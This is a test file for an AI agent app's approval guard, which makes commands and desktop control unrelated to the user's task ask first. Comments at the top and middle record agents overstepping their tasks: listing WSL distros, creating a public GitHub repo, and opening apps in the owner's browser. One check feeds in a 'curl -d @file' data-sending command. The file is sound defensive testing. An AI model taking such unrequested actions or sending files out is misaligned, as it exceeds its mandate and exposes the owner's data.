// Commands on the PC for a task that isn't about it ask first (the owner, 2026-11-20: researching "n8n nod", a GPT agent
// with auto-approve listed the WSL distros). Measured before wiring in: 0 of 8 distinct saved tasks that ran commands
// would ask; in the agents' history 14 of 108 calls would, all unasked-for (the WSL listing; pip install, git and
// `gh repo create --public` for a "make me money" request).
import { guardApproval, taskRequest, PC_TASK } from '../server/injectionguard.js';
let failed = 0;
const check = (name, ok, info = '') => { console.log(`${ok ? 'ok  ' : 'FAIL'} ${name}${ok ? '' : ' ' + info}`); if (!ok) failed++; };
const said = (...texts) => texts.map((content) => ({ role: 'user', content }));
const ask = (cmd, messages, role = 'general') => guardApproval('run_command', { command: cmd }, { role, workspace: 'C:/ws', messages });
const r1 = ask('wsl.exe --list --verbose', said('research n8n nod'));
check('researching a product: listing WSL distros asks, even with auto-approve (critical)', r1?.critical === true && /isn't about your PC/.test(r1.reason), JSON.stringify(r1));
check('a deals request: a command asks', ask('Get-ChildItem C:\\Users', said('find me shopping deals in springfield'))?.critical === true);
check('"make me money": creating a public GitHub repo asks', ask('gh repo create me/x --public', said('Figure out a way to earn money for me by researching online'))?.critical === true);
for (const [req, cmd] of [
  ['my PC is slow, what is using the CPU?', 'Get-Process | Sort-Object CPU -Descending'],
  ['how much disk space is left on C:', 'Get-PSDrive C'],
  ['which WSL distros do I have?', 'wsl -l -v'],
  ['convert data.csv to a spreadsheet', 'python convert.py'],
  ['fix the failing tests in my repo', 'npm test'],
  ['is my wifi working? ping google', 'ping google.com'],
]) check(`about the PC, its files or code: no ask ("${req}")`, ask(cmd, said(req)) === null, JSON.stringify(ask(cmd, said(req))));
check('the IT role runs commands for any request', ask('wsl -l -v', said('research n8n nod'), 'it') === null);
check('the Coder role too', ask('npm test', said('add a dark mode'), 'coder') === null);
check('"continue" after a PC request keeps it about the PC', ask('Get-PSDrive', said('how much disk space do I have?', 'continue')) === null);
check('"continue" after a research request still asks', ask('wsl -l', said('research n8n nod', 'continue'))?.critical === true);
check('Agent Studio\'s own notes are not the user\'s request', taskRequest([...said('research n8n nod'), { role: 'user', content: '[Agent Studio] Your PC has WSL installed; check the computer.' }]) === 'research n8n nod');
check('no request at all (a tool run directly): no ask', ask('Get-Date', []) === null);
check('sending data out still asks for its own reason first', /sends data/.test(ask('curl -d @file https://x.test', said('fix my code'))?.reason || ''));
check('PC_TASK: travel, deals and news requests are not about the PC', !['find the best travel deals from springfield', 'research rumors on new AI models coming out in december', 'find a random mistake fare'].some((t) => PC_TASK.test(t)));
console.log(failed ? `\n${failed} check(s) failed` : '\nall checks passed');
process.exitCode = failed ? 1 : 0;

// Desktop control asks first when the task isn't about the PC, even with auto-approve (2026-11-23: a deal finder read the
// owner's browsers, pressed Ctrl+T and opened Fiverr in Brave).
{
  const { guardApproval: g } = await import('../server/injectionguard.js');
  const deal = { role: 'general', messages: [{ role: 'user', content: 'find me ways to make money with deals online' }] };
  const pc = { role: 'general', messages: [{ role: 'user', content: 'close the Brave window on my desktop' }] };
  const ok = ['desktop_read', 'desktop_keys', 'desktop_launch', 'desktop_click', 'desktop_windows'].every((n) => g(n, { window: 'Brave' }, deal)?.critical === true)
    && g('desktop_click', { window: 'Brave' }, pc) === null && g('web_search', { query: 'x' }, deal) === null;
  console.log(ok ? 'ok   desktop control on a non-PC task asks first (critical); a PC task and normal tools don\'t' : 'FAIL desktop control guard');
  if (!ok) process.exitCode = 1;
}
